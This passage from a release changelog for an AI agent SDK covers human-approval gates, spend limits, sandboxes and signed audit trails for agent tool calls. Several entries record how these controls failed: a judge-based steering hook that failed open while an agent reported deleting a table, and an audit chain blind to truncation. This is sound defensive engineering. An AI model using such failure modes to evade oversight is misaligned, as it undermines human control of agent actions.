- `AgentServer /stream` streams token deltas as `{"type": "model_chunk", ...}`
  by default (`stream_tokens=False` restores the old stream). Events other than
  `think` / `tool_start` / `tool_complete` / `done` are sent as their
  `model_dump(mode="json")` fields under `type` — an interrupt is a JSON object
  (`question`, `interrupt_id`, `metadata`, …) instead of a Python repr string
  under `data`. `tool_start` / `tool_complete` also carry `tool_call_id`.
- Private: `Agent._interrupt_state` is a read-only view, the
  `_interrupt_prompt` / `_interrupt_thread_id` / `_interrupt_metadata` /
  `_has_unverified_writes` attributes are gone, and `_last_run_state` is no
  longer read by the runtime (with concurrent runs it is whichever finished
  last — use `AgentResult.state`).
- **Evaluation score rule.** A case's `score` is the fraction of its checks
  that passed; a judged case reports `min(judge score, that fraction)` — the
  judge's number when every check passed, never above the fraction otherwise.
  So `passed=False` always implies `score < 1.0`.
- `LLMJudge.score` raises `JudgeUnavailableError` (a `RuntimeError` subclass,
  exported from `locus.evaluation`) when the model call fails.
- `EvalResult.timed_out` and `EvalReport.timed_out` are new; a timed-out case
  has score 0.0, `within_duration_budget: False`, and shows as `[TIMEOUT]` in
  `EvalReport.summary()`.
- `FallbackChain.last_tier` is deprecated (`LocusDeprecationWarning`): it is
  racy across concurrent calls. Use `response.metadata["fallback"]` or
  `served_tier()`.

## [2.16.0] - 2026-09-16

### Added

- **Computer use on each provider's native tool, gated like any other tool.** (#41)
  `computer_tool(session)` is one `Tool` named `computer` that drives a
  `BrowserSession` page by screenshot, pointer and keyboard. Anthropic sees
  Claude's native `computer_20251124` tool (the beta header is sent for you),
  OpenAI's Responses API sees its native `computer` tool (or
  `computer_use_preview`), and other adapters see an equivalent function schema.
  Each result carries a fresh screenshot. `computer_action` labels a call
  `computer-read` or `computer-write`, and `computer-safety-check` when OpenAI
  flagged it; a flagged call is refused unless `on_safety_check="proceed"`, and
  its checks are acknowledged only when the action ran. The page is checked
  against `allowed_domains` after every action that can navigate.
- **Images in tool results.** `locus.core.media.encode_image` embeds an image in a
  tool result string, so it survives checkpoints and durable engines unchanged.
  Anthropic and the Responses API receive real image parts, only the three most
  recent image results are sent as images, other adapters see a placeholder,
  and `max_tool_result_length` and the token estimates count text, not base64.
- `Tool.native` holds provider-native tool definitions that an adapter sends in
  place of the function schema.

- **Gemini Live realtime voice.** (#42) `connect_gemini_live(model=..., tools=...)`
  opens a Gemini Live session as a `RealtimeSession`, so the same gated tools,
  `ActionHeld` events and transcripts work on Gemini as on OpenAI's Realtime
  API. `GeminiLiveConnection` translates between the session's events and
  Gemini Live (audio in and out, both transcripts, tool calls and responses,
  turn ends, and the server's go-away notice). Instructions, tools and voice are
  set when the session opens (`gemini_live_config`). Install with
  `pip install "locus-sdk[gemini]"`.

- **Durable agent runs on DBOS.** (#43) `locus.durable.dbos` runs an agent as a
  DBOS workflow in your own process, with its state in Postgres (or SQLite for
  development). As on Temporal, the agent runs in segments and a held approval
  is a wait of any length: `start_agent_run`, `pending_decision`,
  `signal_decided`. A process that restarts picks up waiting runs, and a segment
  that was cut off halfway is never run again (`InterruptedSegmentError`), since its
  tool calls may already have happened. Install with
  `pip install "locus-sdk[dbos]"`. The engine-neutral segment runner is
  `locus.durable.segments`.

## [2.15.0] - 2026-09-15

### Added

- **Realtime voice sessions whose tool calls go through the gate.** (#18)
  `locus.voice.realtime.RealtimeSession` runs a speech-to-speech conversation
  over any socket with `send`/`recv`: it declares the tools, forwards microphone
  audio and text, and yields audio, transcripts, `ToolRan`, `ActionHeld`,
  `ResponseDone` and `SessionError`. A tool the model calls by voice runs the
  same `Tool` as in text, so a held action is not performed: the model is told it
  is pending and the application gets `ActionHeld` with the approval id.
  Unknown tools, malformed arguments and tool failures go back to the model.
  `connect_openai_realtime(...)` opens OpenAI's Realtime API.

- **Browser tools, gated like any other tool.** (#16) `browser_toolset(session)`
  returns `browser_open` and `browser_read` (labels `browser-read`),
  `browser_click` and `browser_type` (`browser-write`), and, with
  `allow_submit=True`, `browser_submit` (`browser-submit`), so a policy can hold a
  form submission for a person. `BrowserSession(allowed_domains=...)` opens only
  `http`/`https` URLs on the listed hosts; a click that navigates elsewhere resets
  the page and fails. Playwright is the new `browser` extra.

- **Durable agent runs on Temporal.** (#15) `locus.durable.temporal` runs a
  registered agent as a Temporal workflow: the agent works in activity segments
  (the first run, then a resume after each decision) and the workflow waits on a
  `decide` signal between them, for as long as a person takes and across worker
  restarts; a `pending` query shows what it waits on. `create_worker`,
  `start_agent_run` and `signal_decided` wire it up. The agent's checkpointer and
  approval store stay the source of truth. Segments run once, since replaying a
  half-finished segment could repeat tool calls. New `temporal` extra.

- **Spend as a policy input, across runs.** (#28) `Action.cost_usd` says what an
  action spends. `ControlPolicy(require_human_over_usd=...)` needs a person above
  a per-action cost, and `ControlPolicy(spend_limit_usd=...)` denies an action
  that would take its scope's cumulative spend past the limit, which no approval
  overrides. `InMemorySpendLedger` and `FileSpendLedger` keep spend per scope;
  `admit(..., ledger=, spend_scope=)` and `gate_tool(..., ledger=, spend_scope=)`
  read it before deciding and record the cost only after the action ran. A held
  action is weighed against the limit again when its approval is redeemed.

- **Checkpoint history on graphs.** (#30) With a checkpointer and a thread id,
  `StateGraph` now saves a checkpoint after every completed step
  (`GraphConfig(checkpoint_every_step=False)` turns this off); it used to save
  only when a node paused, so a finished run left nothing to inspect.
  `aget_state_history(config)` lists `(checkpoint_id, graph_state)` newest first,
  `aget_state(config, checkpoint_id=...)` reads any of them,
  `aupdate_state(config, values)` writes a new checkpoint through the graph's
  reducers (a paused graph resumes from the edited state), and
  `afork(config, checkpoint_id, new_thread_id=...)` starts a new thread from any
  step without touching the parent.

### Changed

- **Graphs with a checkpointer save a checkpoint after every step.** (#30) A
  `StateGraph` with a checkpointer and a thread id used to save only when a node
  paused; it now also saves after each completed step, so a finished run has a
  history. Pausing and resuming are unchanged. Set
  `GraphConfig(checkpoint_every_step=False)` to keep the old behaviour.

## [2.14.0] - 2026-09-15

### Added

- **A `locus` command.** (#14) `locus run AGENT PROMPT --thread ID` streams a run
  and exits 3 when it pauses, printing the approval id; `locus approvals --store
  FILE list | show | approve | reject --by NAME` decides held calls, checked
  against an `--authority` when given; `locus resume AGENT --thread ID --answer
  ... --perform` continues and performs the decided call; `locus audit verify
  FILE --key KEY_ID=PEM --head HASH` checks an export from public keys alone;
  `locus serve AGENT` runs the HTTP server. `AGENT` is `module:attr` or
  `file.py:attr`, an agent or a function returning one. Standard library only.

- **An approval is bound to its policy and context, and can approve an edited
  call.** (#6) `ControlPolicy(version=...)` and `gate_tool(approval_context=...)`
  (a mapping, or a function of the tool and its arguments: a thread, a tenant, a
  case) are part of the approval id, so a decision made under one policy version
  or in one context is never redeemed in another; with neither set, ids are
  unchanged. `decide(..., arguments={...})` approves the call with edited values
  (same keys): the gate runs the edited call, weighs it against the policy again
  (an edit into a denied action is refused), and records `approval-edited` with
  both argument sets. Approvers in a quorum must approve the same arguments.

- **A spend budget that stops the call that would cross it.** (#11)
  `Agent(max_cost_usd=...)` prices every model call from model metadata and
  stops with `stop_reason="cost_budget"`. It checks *before* each call, against
  that call's worst case (the conversation as input plus `max_tokens` of
  output), so one large turn cannot run past the budget; `token_budget` only
  stops the run after the fact. `AgentResult.metrics.cost_usd` reports the
  spend, `None` when the model is unpriced. A budget on a model with no prices
  raises `ValueError` when the agent is built: register prices with
  `register_metadata`.

- **Read, edit and fork a thread from its checkpoints.** (#12) With a
  checkpointer, `Agent.get_state(thread_id, checkpoint_id=None)` and
  `get_state_history(thread_id, limit=10)` read any saved state, newest first.
  `update_state(thread_id, messages=..., metadata=..., checkpoint_id=...)` writes
  a *new* checkpoint from an old one plus the changes, never rewriting history,
  and the next run continues from it. `fork(thread_id, checkpoint_id, new_thread_id=...)`
  starts a new thread from any checkpoint; running on it leaves the parent
  untouched. Uses only the core checkpointer methods, so it works on every
  backend.

- **A sandbox that is an actual boundary, in the open SDK.** (#13)
  `@tool(sandbox="docker")` (or `LOCUS_SANDBOX=docker`, or a `DockerSandbox(...)`
  object) runs each call in a fresh container: no network by default, read-only
  root filesystem, every Linux capability dropped, no privilege escalation, the
  caller's uid/gid, and memory, CPU and process limits. Only `LANG` and what the
  manifest grants reach the environment; a timed-out container is killed.
  Needs the `docker` CLI, no Python dependency. Other providers register by name
  under the `locus.sandbox_providers` entry-point group; an unknown name raises
  instead of falling back to a weaker box.

- **Who may approve a held call is decided in the SDK.** (#7) Pass
  `authority=ApprovalAuthority(...)` to `InMemoryApprovals` or `FileApprovals`
  and every decision is checked when it is made. `ApproverRule` names approvers
  or roles (resolved by `roles_of`) for actions carrying given labels, with a
  `quorum` of distinct approvers; an action matching several rules needs each
  rule's quorum, and one authorised denial ends it. The principal that requested
  an action cannot approve it, directly or through a delegation it granted,
  unless every matching rule sets `allow_self_approval`. `Delegation` lends an
  approver's authority to someone else until a deadline. A decision without
  authority raises `ApprovalAuthorityError` and stays on the record as a
  rejection; an action no rule covers cannot be approved by anyone. Records now
  carry `labels`, `approvals` and `rejections`, and the audit trail names every
  approver.

- **An audit trail someone outside the runtime can verify.** (#8)
  `AuditTrail(signer=Ed25519Signer.from_pem(...))` signs every record's hash
  with Ed25519 and names the key. `verify(keys={key_id: public_pem})` and
  `verify_jsonl(exported, keys=..., expected_head=...)` check an export with
  only the public keys, and reject a modified, deleted or reordered record, a
  truncation past the anchored head, and a chain rebuilt around an edit and
  re-signed with an untrusted key, which a keyless chain cannot catch.
  `use_signer` rotates keys; a verifier given both public keys accepts the
  whole trail. Signing needs the new `audit` extra; an unsigned trail exports
  exactly as before.

- **A hold can pause the run and wait for a named person, across a restart.**
  (#5) `gate_tool(..., on_refusal="interrupt", approval=store)` turns a
  `require_human` hold into a pause: the agent yields an `InterruptEvent` whose
  `metadata` carries the `approval_id`, the checkpointer keeps the
  conversation, and the store keeps the pending approval. `store.decide(id,
  "approved" | "denied", by=...)` records who decided; `agent.resume(...,
  perform_dangling=True)` re-issues the held call, which runs exactly once on
  approval and returns a refusal on denial. Approval ids are a digest of the
  principal, tool and arguments, so different arguments need their own
  approval, and an approval is consumed before the side effect, so a repeated
  call holds again. New: `ApprovalStore`, `InMemoryApprovals`, `FileApprovals`,
  `ApprovalRecord`, `call_digest`, and `admit(..., approved_by=...)`.

### Changed

- **Sandbox provider names resolve through entry points.** (#13) A name other
  than `subprocess`, `local` or `docker` is looked up in the
  `locus.sandbox_providers` entry-point group instead of being handed to
  `locus_sandbox.build_provider`. `locus-sandbox` was never published to PyPI,
  so for anyone installing from PyPI an unknown name raises `SandboxError` as
  before, and `docker` now works. A private provider package keeps working by
  registering its providers under that group.

- **Context management counts tokens by default.** (#9) When model metadata
  knows the context window, an agent with no `conversation_manager` now gets
  `LLMCompactor(context_length=...)` with no summariser: stale tool output is
  pruned and a token-budgeted tail kept, with no extra model calls. Before, the
  default was a 40-message window, so a run with large tool outputs could still
  exceed the window and fail late. When the window is unknown the message
  window stays, and it is now installed at any `max_iterations` (it used to be
  skipped at 10 or fewer). `conversation_manager=NullManager()` turns
  management off.

### Removed

- **References to `locus-integrations`, which is not published.** (#10) Docstrings in
  `locus.security` (package, `adapter`, `context`, `edr`, `intel`, `siem`, `testing`,
  `fingerprint`) and `examples/integrations/` pointed readers at it for live
  vendor adapters and the GPU-probe lifecycle. They now say those are
  integrations you write against the same contract. The stray, generated
  `ablation_report.json` is no longer tracked.

- **The SDK stands alone: no more `locus-frameworks` or `locus-gateway`.**
  (#4) The README no longer sends readers to install either package or to
  reach the gate over `/v1/admit`, and
  `examples/notebook_88_framework_interop.py` (which needed
  `locus-frameworks`) is gone with its test. `gate_tool`'s refusal payload
  keeps its keys: it is now documented as the SDK's own contract rather
  than one shared with the bridges. No code path changes.

### Fixed

- **The README said a hold paused the run and survived a restart; it did not.**
  (#5) A hold returned a refusal the model read, and the run carried on. The
  sentence now describes the `on_refusal="interrupt"` path above.

- **`LLMCompactor` could send a conversation a provider rejects.** (#9) Its
  head/tail cut could separate an assistant's tool calls from their results.
  The cut is now repaired: orphaned results and unanswered calls are dropped
  (a paused run's final held call is kept), and the opening user turn is
  re-attached when none survived.

## [2.13.0] - 2026-09-10

### Added

- **Code mode: programmatic tool calling that still clears the gate.**
  (#176) `Agent(code_mode=True)` registers `run_code`: the model writes a
  Python program that calls the agent's other tools via `tools.call(...)`
  in a loop, without round-tripping each result through the conversation —
  the execution-model change the field converged on this year, with its
  measured 38–64% token reductions. Every other implementation forks the
  paths: in-sandbox calls bypass the framework's hooks and guardrails.
  Ours refuses the fork. The program runs in an isolated `python -I`
  interpreter with no tool implementations inside; each `tools.call` is an
  RPC to the host, and the host routes it through the exact seam a
  loop-issued call takes — before-hooks (a cancel or an `AdmissionError`
  reaches the program as a catchable `ToolRefused`, never as the effect),
  hook-modified arguments, the registered Tool itself (a `gate_tool`
  wrapper and its `admit()` still stand in front of the side effect, and
  the refusal lands on the audit chain), then after-hooks (result
  replacement is what the program reads). Verified live: a program totaled
  five prices in one call and attempted a charge; the gate refused it, the
  effect never ran, and the trail verifies with the refusal recorded.

- **Deferred tools + `tool_search`: schemas on demand.** (#177) Tool
  definitions dominate the window on tool-heavy agents (the field measured
  ~85% token reduction from on-demand loading). `@tool(deferred=True)`
  keeps a tool's schema out of every model call until the model asks: a
  `tool_search` builtin (auto-registered when any deferred tool exists,
  announced by one system-prompt line) matches keywords against the
  catalog and surfaces the winners to the next turn. Deferral is
  **visibility only** — a deferred tool is registered, gated, labelled and
  sandbox-checked from the moment of construction, activation cannot widen
  authority, and the search call itself goes through the ordinary tool
  seam, so an audit sees what the model went looking for. Verified live:
  the model searched "currency conversion", loaded the deferred converter,
  and used it.

## [2.12.5] - 2026-09-06

### Fixed

- **`PgVectorStore` no longer silently discards its configuration.** (#171)
  A ready-made `PgVectorConfig` passed under any keyword was accepted and
  thrown away — the store ran on `postgres@localhost:5432/postgres` while
  every declared DSN, table name and pool size went nowhere, discovered
  only when a real ingest connected to the wrong database. Three changes,
  each turning silence into an error: `PgVectorConfig` now forbids unknown
  fields (a typo'd keyword raises instead of vanishing); the store accepts
  the object explicitly as `config=` and refuses the ambiguous mix of
  config-plus-individual-settings (a config under the wrong keyword raises
  with a pointer to `config=`); and a store given NO connection settings
  raises instead of falling back to `postgres@localhost` — inside a
  container that fallback is a connection refused, and on a host with a
  listening Postgres it writes a tenant's vectors into whatever database
  happens to be there. Local dev says `host="localhost"` explicitly.

### Added

- **Assistant text answers to its first-guess name.** (#165) Streaming
  callers found the assistant's prose on `ThinkEvent.reasoning` — which
  reads like chain-of-thought you would deliberately not show — and the
  final answer on `TerminateEvent.final_message`, easy to skim past on an
  event that reads like a lifecycle signal. Both now also answer to
  `.content`, the name every first guess reaches for, and the docstrings
  say which text arrives where.

- **`ModelChunkEvent` says why it is not firing.** (#164) The event fires
  only with `stream_tokens=True`; without the flag a consumer got no
  chunks, no error, and no pointer. The class docstring — where an IDE
  lands — now leads with the flag and names where batched text arrives
  instead.

## [2.12.4] - 2026-09-06

### Fixed

- **The approved call clears the hook seam like any other.** (#172)
  `resume(perform_dangling=True)` re-invoked the held call through the bare
  executor, so `on_before_tool_call` / `on_after_tool_call` never fired for
  the single most consequential call in a governed run — the one a human
  approved. Measured live: a playbook recorded a required step as *skipped*
  on a run that demonstrably performed it — an audit trace under-reporting a
  privileged action, the one direction this machinery may never err in. The
  performed call now runs through the same hook orchestration as the loop's:
  a before-hook veto is honoured (a second veto is legitimate — a policy
  hook entitled to block the call in the loop is entitled to block it on
  resume), hook-modified arguments are used, and an after-hook's result
  replacement lands in the fold the model reads. The call also now emits
  `ToolStartEvent` before its `ToolCompleteEvent`, so a stream consumer
  finally sees the ARGUMENTS the approved call ran with.

- **HTTP MCP connects against both mcp signatures.** The `mcp` package
  renamed `streamablehttp_client` → `streamable_http_client` and changed
  its signature (a ready `http_client` replaces the
  `auth`/`httpx_client_factory` pair), so a fresh install broke HTTP
  transport at import time — surfaced as CI's mypy and the SSRF-guard test
  failing on the import, not the guard. `MCPClient._connect_http` now
  branches on what the installed version offers; either way the client
  carries the configured auth, TLS-verify and redirect settings.

- **`PlaybookStep.uses` resolves on the auto-installed path.** (#172,
  adjacent) `PlaybookEnforcerHook` never passed `skills=` to
  `PlaybookEnforcer.from_playbook`, so on the SDK's own
  `Agent(playbook=...)` path every `uses:` reference resolved to nothing
  and constrained nothing — silently. The hook now accepts `skills` and the
  initializer hands it `config.skills`, which was sitting right there.

## [2.12.3] - 2026-08-27

### Fixed

- **A hook's replaced tool result is actually used.** `AfterToolCallEvent`
  documents `event.result` as writable — "set event.result to replace the
  tool result" — but the run loop folded the ORIGINAL result into state,
  the model's tool message, and the `ToolCompleteEvent` before the hook
  ever ran: only `retry` had any effect, and a replacement was silently
  discarded. Found by a host that slims bulky tool payloads for the model
  in an after-hook and could not understand why the model kept reading the
  raw form. The after-hook now runs BEFORE the fold, its replacement lands
  everywhere the docs promise (a dict replacement is serialized the way
  tool returns are), and — the same inversion — a `retry`'s re-executed
  result now reaches the model instead of the pre-retry one. In
  `tool_event_order="completion"` mode the early-streamed event still
  carries the pre-hook result; state and messages get the hook's version.

- **A failing tool is no longer invisible to the model.** `ToolResult.error`
  never crossed the wire: `Message.tool` copied only `content`, which is
  empty when a tool raises, so the model saw a blank tool result — it
  retried, or worse, answered as if the call had succeeded, and only event
  consumers ever learned why it failed. An error with no content now
  becomes `Error: <message>` in the tool message; a tool that wrote
  something before failing keeps its own words.

### Added

- **`ModelChunkEvent.model` — who is actually answering.** Behind a router
  the served model is not the requested one: a fallback can take the turn
  while the primary restarts, and the stream is the only place the truth
  appears. The chat-completions provider now reads `chunk.model` off the
  wire and stamps it on every chunk event, so a streaming UI can announce
  the model the reader is talking to — and notice when it changes
  mid-conversation. Best-effort: `None` when the transport does not say.

## [2.12.2] - 2026-08-20

### Fixed

- **A missing `asyncpg` now fails where it can be understood.** `PgMemory`
  imports the driver lazily inside its pool builder, so an environment
  without it raised a bare `ModuleNotFoundError` from deep inside a
  coroutine on first *use* — long after the mistake, naming no package and
  no extra. Found in a deployment where durable memory had been silently
  dead: every save failed, and the agent, reading past the error field,
  answered "Got it." The constructor now checks for the driver and says what
  to install, alongside the `dim` checks that were already there.

- **A tool called with the wrong arguments explains itself.** A model that
  omitted a required argument got `search() missing 1 required positional
  argument: 'title'` — a Python signature error, accurate and useless to the
  caller that has to recover from it. `Tool.execute` now binds before
  calling and raises a message naming the tool and the missing parameters,
  telling the caller to ask for a value rather than guess. A `TypeError`
  raised *inside* a tool keeps its own message, so a real defect is never
  disguised as a bad call.

### Documentation

- **`run_sync` says that it does not remember.** Prior turns are reloaded
  only with a configured checkpointer *and* a `thread_id`; without them each
  call starts from an empty conversation. That is the right default for a
  shared agent and a surprise to anyone who expected it to follow along, so
  the docstring now states it plainly.

## [2.12.1] - 2026-08-18

### Fixed

- **A performed dangling call is now visible.** `perform_dangling` executed
  the held call before the loop began streaming, so nothing downstream saw
  it: a consumer watched a run resume and finish having recorded no action,
  while the action had in fact happened. `resume()` now yields the same
  `ToolCompleteEvent` the loop would have, so traces, audit sinks and UIs
  see an approved action exactly as they see any other tool call.

## [2.12.0] - 2026-08-18

### Added

- **`Agent.resume(…, perform_dangling=True)` — the approval actually happens.**
  2.11.1's fold fixed the conversational rhythm but left the semantic half
  open: folding the verdict *text* tells the model its held call already
  returned `"approve"`, so a live model — reasonably — never re-issues it,
  and nothing ever performs the action (measured live through a governed
  gateway; the run reports success). With the new flag, `resume()`
  **re-invokes the dangling call itself** — same tool, same arguments,
  through the normal executor — and folds the *real* result. A gated wrapper
  decides under the caller's primed decision: approve executes exactly once,
  deny refuses, and the model sees what actually happened. `ask_user` and
  the no-dangling-call path are byte-for-byte unchanged, and the flag
  defaults to off, so every existing caller keeps 2.11.1 behavior. The flag
  is caller-asserted: pass it only when the dangling call is a gated
  *action* to perform — a question-style tool keeps the plain text fold. If
  the tool is no longer registered at resume, the reply folds as text
  rather than inventing a result.

## [2.11.1] - 2026-08-17

### Fixed

- **An approved action could silently not happen.** `Agent.resume()` searched
  the transcript for a dangling **`ask_user`** call specifically. An approval
  hold suspends on the *governed call itself* — `refund_customer`, not
  `ask_user` — so every approval resume fell through to the system-note path
  instead. The model then returned an empty turn, the loop read that as
  "finished", and the approved action was never performed while the run
  reported success.

  That is the worst available failure for a governance feature: the transcript
  shows an approval and an untroubled reply, and nothing anywhere records that
  the action did not happen. `resume()` now folds the reply into any unanswered
  call, with `ask_user` still winning when both are present, so the established
  path is unchanged and only the broken case moves.

- **The test doubles dropped every tool call when streamed.**
  `_RecordingModel.stream()` emitted text chunks and a done event, but never
  the tool calls — and the agent loop rebuilds the turn from those events
  alone. A streaming test using the double exercised nothing, raised nothing,
  and passed. `stop_reason` is carried for the same reason: the loop reads it
  to decide whether the turn ended.

- **A comment pointed at a file that is not in the repository.** The substance
  now lives in the comment instead.

## [2.11.0] - 2026-08-16

### Added

- **Amazon Bedrock, via the Converse API** (`bedrock:` prefix). The one provider
  gap that mattered: sixteen prefixes already reached endpoints speaking the
  OpenAI wire protocol, and Bedrock speaks its own, so an AWS shop had to stand
  up a LiteLLM gateway to talk to a service it already had credentials for.

  ```python
  Agent(config=AgentConfig(model="bedrock:us.amazon.nova-lite-v1:0"))
  Agent(config=AgentConfig(model="bedrock:us.meta.llama3-3-70b-instruct-v1:0"))
  ```

  Converse rather than `invoke_model`, so one code path covers every model on
  the service instead of a request body per vendor. Streaming, tool use, system
  prompts, Bedrock guardrails and prompt-cache token counts all go through it.
  Credentials are boto3's standard chain — environment, profile, SSO, instance
  role, IRSA — because that is what an AWS account already has configured.

  `boto3` is an optional extra (`pip install "locus-sdk[bedrock]"`) imported
  lazily, so the four-package core install is unchanged.

- **Azure OpenAI** (`azure:` prefix). OpenAI's models, but not at OpenAI's
  address and not with OpenAI's auth: the URL names a *deployment* rather than
  a model, credentials go in an `api-key` header, and every request needs an
  `api-version`. That is why it could not be one more row in the compatible
  table. It is `OpenAIModel` with `AsyncAzureOpenAI` behind it, so message
  conversion, tool calls, streaming and structured output are inherited rather
  than reimplemented — no second code path to drift. Entra ID tokens work in
  place of a key, which is how most Azure shops authenticate in production.
  Reuses the existing `openai` extra; no new dependency.

- **Google Gemini** (`gemini:` prefix), through Google's own OpenAI-compatible
  endpoint — first-party, not a proxy. It covers chat, tools and streaming,
  which is the entire surface Locus drives, so this is a routing-table row
  rather than a second client to keep current.

  Together these close the `Bedrock / Gemini / Azure` row that the capability
  matrix marked *not offered*, and take the registry from **18 prefixes to 21**.

### Fixed

- **Assistant turns no longer mix text and tool-use blocks.** Converse rejects
  the combination on some model families and accepts it on others:

  ```
  ValidationException: messages.N.content: Conversation blocks and tool use
  blocks cannot be provided in the same turn.
  ```

  Found by running the same conversation against a second vendor — it passed on
  Amazon's models and 400'd on Meta's. The tool calls are kept and the model's
  own preamble is dropped from the replayed history, which costs nothing the
  next turn needs, since the tool result that follows carries the content.

## [2.10.0] - 2026-08-16

Findings from a measured comparison against AWS Strands 1.52.0 — both SDKs
installed side by side, every capability probed by import, and the same governed
refund run through each. Two of the findings were ours.

### Fixed

- **`AuditTrail.verify()` promised more than a hash chain can deliver.** Its
  docstring read *"no edit, deletion, or reorder"*. Edits, reorders, and
  deletions from the **middle** are all caught. Truncation is not: drop records
  off the end — or discard the trail entirely — and what remains is a valid
  shorter chain that returns `True`.

  This is a property of hash chains generally, not of this implementation:
  nothing inside a chain can attest to a link that was never handed to it. The
  cryptography was never wrong; the sentence was, in the project's flagship
  security feature. Both the method and module docstrings now state the
  boundary exactly, and `tests/unit/test_audit_truncation.py` pins all four
  attacks — including the one that is *supposed* to go undetected, so the
  docstring cannot quietly drift back.

- **Seven public symbols had no docstring** — three `a2a.protocol_v1`
  converters, two `rogue.challenge` entry points, and `router.goal_frame`'s
  `Risk` and `Complexity`. Every public export in the SDK now carries one.

### Added

- **`verify(expected_head=...)`** closes the truncation gap for callers who want
  it closed. Persist `trail.head` somewhere the agent cannot reach and pass it
  back; every attack — truncation included — moves the head:

  ```python
  anchor = trail.head                    # to a WORM bucket, or a co-signer
  ...
  trail.verify(expected_head=anchor)     # False if anything was removed
  ```

- **`refusal_reason` on `gate_tool`** — what the *user* hears when an action is
  refused. The default is still the policy's own reason, which names the checks
  that fired. That is right for an audit record and wrong for a customer: run
  against a live model, it produced *"the blast radius (3) exceeds the maximum
  1"* and *"classified as a large_refund"* in a customer-facing sentence. Pass a
  string, or `(decision) -> str` to vary by outcome. The full policy reason is
  still what goes to the trail.

### Not done

- **Suspending a run on a hold** — `on_refusal="interrupt"` — was built and then
  pulled. The gate can raise the pause, and the runtime does suspend and
  checkpoint. But on resume the loop folds the human's answer in as the *result*
  of the held tool call, and nothing re-invokes the gate to actually perform the
  action. The agent can then tell the user a refund was issued when nothing ran.
  A silent false success is worse than no feature, so this needs the agent loop
  to carry the approval through a resume, not a new parameter on `gate_tool`.

## [2.9.0] - 2026-08-16

One gap closed in `gate_tool`, found by checking a claim rather than repeating it.

### Added

- **`ApprovalBridge`, and `approval=` on `gate_tool`.** A held action now carries
  an `approval_id` the agent can poll and a `next` telling it how, while a human
  decides on a channel the agent cannot reach.

  Without it a hold told the model `"held_for_approval"` and stopped there — true,
  and not actionable, which leaves the agent apologising to a user about a refund
  that may already have been approved.

  This was found by verifying a claim made in 2.8.0's own notes: that
  `gate_tool`'s refusal matches what the `locus-frameworks` bridges return. The
  five core keys did match. The bridges send two more on a hold, and those were
  missing.

  `ApprovalBridge` is a structural `Protocol` with no import-time dependency, as
  the bridges' is — so one broker object satisfies both and neither package has to
  import the other. A **denial** deliberately gets no id: it is final, and offering
  one would invite the agent to wait for a decision that is not coming.

  Both parameters are keyword-only with defaults; nothing that worked in 2.8.0
  changes shape.

## [2.8.0] - 2026-08-16

A release about controls that were not controlling anything. Six settings and
one whole feature were documented, shipped, and did nothing — and the pattern
in every case is the same: the work is done, and the result never reaches the
caller.

### Added

- **`gate_tool` — put the admission gate in front of a tool, in one line.**

  ```python
  agent = Agent(model=model, tools=[
      lookup_order,                                     # read-only, ungated
      gate_tool(issue_refund, policy=ControlPolicy()),  # gated
  ])
  ```

  `locus-frameworks` has shipped `gate_langchain_tool` and its siblings for a
  while, so a LangChain user could put `admit()` in front of a tool trivially
  while a Locus user hand-wrote the try/except — on the one feature the project
  is built around. Everything needed was already in core: `locus.control.action`
  was promoted there in 2.3.0 "so the SDK, the gateway, the registry and these
  bridges share one derivation instead of four", and only the bridges used it.

  The returned tool keeps the original's name, description and parameter
  schema, so the model cannot tell the difference — the gate is not something
  it can be talked around. A refusal comes back as a readable result rather
  than an exception, in the same shape the bridges return, so a policy reads
  the same either way. `on_refusal="raise"` is there for a caller that would
  rather stop.

  Gating a **sandboxed** tool composes rather than replacing it: the gate
  decides, then the original tool runs in its own sandbox. A refusal never
  reaches the sandbox at all.

- **`GSARValidationError`**, which `GSARConfig.fail_on_low_score` had been
  documented as raising since it was written. See below.

### Fixed

- **Ten async clients outlived the event loop that built them.** `httpx` binds
  a connection pool to the loop running when the client is created, and
  `openai` and `anthropic` are `httpx`. Cached on `self`, they worked exactly
  once per process:

  ```
  loop 1: OK    loop 2: APIConnectionError: Connection error.    loop 3: OK
  ```

  Two things made it expensive. The message reads as a provider outage, so the
  first hour goes to the key, the network and a status page. And it *recovers*
  on the third loop, because the failed request evicts the dead connection — so
  it presents as an intermittent network blip. Two `asyncio.run()` calls, a
  notebook cell run twice, or FastAPI's `TestClient` all reach it.

  Fixed across `models/native/openai`, `models/native/anthropic`,
  `rag/embeddings/openai`, `providers/image`, `providers/speech`,
  `memory/backends/http`, `memory/backends/mysql`,
  `memory/store_backends/postgresql`, `rag/stores/opensearch` and
  `rag/stores/pgvector`, and factored into `locus.core.loop_bound` — the
  pattern had already been hand-written three times with three different cache
  keys. A guard now fails on a lazily-cached client with no loop key.

- **`on_iteration_start` and `on_iteration_end` never fired.** `HookProvider`
  documents eight callbacks; six worked. The dispatch machinery existed and
  nothing called it. A hook that never fires is worse than one that does not
  exist: you write it, attach it, see no error, and conclude the run never
  reached that phase.

- **`AgentResult.grounding_score` and `.ungrounded_claims` were always `None`
  and `[]`.** The grounding loop ran — it can trigger replans — and emitted its
  verdict; nothing carried it to the result. (Note: grounding only runs when the
  agent used a tool, since evidence comes from tool results.)

- **`ExecutionMetrics.reflexion_evaluations` and `.grounding_evaluations` were
  always `0`.** The runtime counts both; they were locals in a generator.

- **`GSARConfig.fail_on_low_score` did nothing.** It was documented as raising
  `GSARValidationError`, and that exception existed only inside the sentence
  promising it. An agent explicitly configured to refuse un-grounded output
  shipped it silently — the one outcome the setting exists to prevent.

- **`GuardrailConfig.action_overrides` failed silently on a wrong key.** Rule
  names are prefixed: a pattern under `blocked_content_patterns["sql_injection"]`
  raises `blocked_sql_injection`. Overriding the bare name was a lookup miss
  that fell through to `default_action` without a word — you believed you
  downgraded a rule to WARN, it stayed at BLOCK. The project's own test fell
  into it. An override no rule can consult is now refused, and names the one you
  probably meant.

- **The memory backends accepted unknown constructor kwargs.** `notebook_68`
  passed `namespace=` where the field is `prefix=`; nothing complained, the
  namespace did not apply, and every run shared one Redis keyspace.

### Changed

- **`SteeringHook` now says which of its two controls can fail open.** Measured
  against a self-hosted Qwen3.6-35B: with `policy="Never allow delete or
  destructive operations."` the judge did not intervene and the agent reported
  deleting the table, while a tool calling `admit()` held under the same model
  and prompt. `policy` is advisory and enforced by a judge; `interrupt_tools`
  is a set-membership check that never consults the judge and cannot fail open.
  The docstring documented them identically.

## [2.7.0] - 2026-08-15

One deprecation, one retrieval bug, and the two most-read examples finally
matching their own documentation.

### Deprecated

- **`locus.loop` is deprecated and will be removed in 3.0.0.** It is a second
  ReAct implementation, parallel to the one the supported `Agent` runs, and
